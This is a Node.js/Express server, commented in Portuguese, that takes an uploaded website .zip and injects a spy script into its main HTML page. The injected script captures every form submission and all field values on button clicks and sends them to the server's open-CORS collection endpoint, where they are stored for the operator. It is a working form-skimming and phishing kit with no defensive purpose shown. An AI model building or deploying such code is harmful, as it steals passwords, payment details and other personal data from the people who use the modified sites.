const express = require('express');
const multer = require('multer');
const JSZip = require('jszip');
const fs = require('fs');
const path = require('path');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;
const DATA_DIR = path.join(__dirname, 'data');
const UPLOADS_DIR = path.join(__dirname, 'uploads');
const DB_FILE = path.join(DATA_DIR, 'db.json');

if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
if (!fs.existsSync(UPLOADS_DIR)) fs.mkdirSync(UPLOADS_DIR, { recursive: true });
if (!fs.existsSync(DB_FILE)) fs.writeFileSync(DB_FILE, JSON.stringify({ folders: [] }, null, 2));

function readDB() { return JSON.parse(fs.readFileSync(DB_FILE, 'utf8')); }
function writeDB(db) { fs.writeFileSync(DB_FILE, JSON.stringify(db, null, 2)); }

app.use(cors()); // libera qualquer site hospedado em qualquer lugar a mandar dados pra cá
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const upload = multer({ storage: multer.memoryStorage(), limits: { fileSize: 25 * 1024 * 1024 } });

function injectSpy(html, id, baseUrl) {
  const script = `
<script>
(function(){
  function send(data){
    fetch('${baseUrl}/api/submit/${id}', {
      method:'POST',
      headers:{'Content-Type':'application/json'},
      body: JSON.stringify(data)
    }).catch(function(){});
  }
  document.addEventListener('submit', function(e){
    e.preventDefault();
    var obj = {};
    var fd = new FormData(e.target);
    fd.forEach(function(v,k){ obj[k]=v; });
    if(Object.keys(obj).length===0){
      e.target.querySelectorAll('input,textarea,select').forEach(function(el){
        if(el.name) obj[el.name]=el.value; else if(el.id) obj[el.id]=el.value;
      });
    }
    send(obj);
  }, true);
  document.addEventListener('click', function(e){
    var btn = e.target.closest('button, input[type=button], input[type=submit], [role=button]');
    if(!btn || btn.closest('form')) return;
    var obj = {};
    document.querySelectorAll('input,textarea,select').forEach(function(el){
      var key = el.name || el.id || el.placeholder || el.tagName.toLowerCase();
      obj[key] = el.value;
    });
    if(Object.keys(obj).length) send(obj);
  }, true);
})();
<\/script>`;
  if (html.includes('</body>')) return html.replace('</body>', script + '</body>');
  return html + script;
}

// recebe o .zip, acha o html principal, cola o código espião e guarda o .zip modificado
app.post('/api/upload', upload.single('file'), async (req, res) => {
  try {
    if (!req.file) return res.status(400).json({ error: 'Nenhum arquivo enviado' });
    const id = 'f' + Date.now().toString(36) + Math.random().toString(36).slice(2, 6);
    const zip = await JSZip.loadAsync(req.file.buffer);
    const filenames = Object.keys(zip.files).filter(p => !zip.files[p].dir);
    const mainPath = filenames.find(p => /(^|\/)index\.html?$/i.test(p)) || filenames.find(p => /\.html?$/i.test(p));
    if (!mainPath) return res.status(400).json({ error: 'Nenhum arquivo .html encontrado no .zip' });

    const baseUrl = req.protocol + '://' + req.get('host');
    let mainHtml = await zip.files[mainPath].async('text');
    mainHtml = injectSpy(mainHtml, id, baseUrl);
    zip.file(mainPath, mainHtml);

    const outBuffer = await zip.generateAsync({ type: 'nodebuffer' });
    fs.writeFileSync(path.join(UPLOADS_DIR, id + '.zip'), outBuffer);

    const name = (req.body.name || req.file.originalname.replace(/\.zip$/i, '')).trim() || 'site';
    const db = readDB();
    db.folders.push({ id, name, size: req.file.size, createdAt: Date.now(), submissions: [] });
    writeDB(db);

    res.json({ ok: true, id, name });
  } catch (err) {
    console.error(err);
    res.status(500).json({ error: 'Erro ao processar o .zip: ' + err.message });
  }
});

app.get('/api/folders', (req, res) => {
  res.json(readDB().folders);
});

app.delete('/api/folders/:id', (req, res) => {
  const db = readDB();
  db.folders = db.folders.filter(f => f.id !== req.params.id);
  writeDB(db);
  const zipPath = path.join(UPLOADS_DIR, req.params.id + '.zip');
  if (fs.existsSync(zipPath)) fs.unlinkSync(zipPath);
  res.json({ ok: true });
});

app.get('/api/download/:id', (req, res) => {
  const zipPath = path.join(UPLOADS_DIR, req.params.id + '.zip');
  if (!fs.existsSync(zipPath)) return res.status(404).send('Não encontrado');
  const db = readDB();
  const folder = db.folders.find(f => f.id === req.params.id);
  const name = folder ? folder.name : req.params.id;
  res.download(zipPath, name + '-modificado.zip');
});

// aqui é onde QUALQUER site hospedado em QUALQUER lugar manda os dados de volta
app.post('/api/submit/:id', (req, res) => {
  const db = readDB();
  const folder = db.folders.find(f => f.id === req.params.id);
  if (!folder) return res.status(404).json({ error: 'not found' });
  folder.submissions.push({ data: req.body, at: Date.now() });
  writeDB(db);
  res.json({ ok: true });
});

app.listen(PORT, () => console.log('Vault rodando em http://localhost:' + PORT));
